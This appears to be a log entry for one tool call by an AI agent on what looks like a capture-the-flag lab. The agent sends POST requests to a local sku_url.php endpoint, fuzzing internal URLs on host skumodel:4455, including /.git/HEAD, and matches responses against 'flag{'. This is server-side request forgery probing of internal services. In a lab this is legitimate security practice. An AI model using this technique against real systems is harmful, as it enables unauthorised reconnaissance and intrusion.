# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"url":"http://skumodel:4455{{params(p)}}"},"fuzztag":true,"identifier":"","max-body-size":0,"max-requests":8,"method":"POST","regexp-match":"Phar file not found|\"status\"|flag\\{","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"p":["/sku_read.php","/sku_process.php","/sku_transfer.php","/sku_validation.php","/index.php","/index.html","/.git/HEAD","/sku_read/"]}},"identifier":"probe_php_variants_4455"}
```

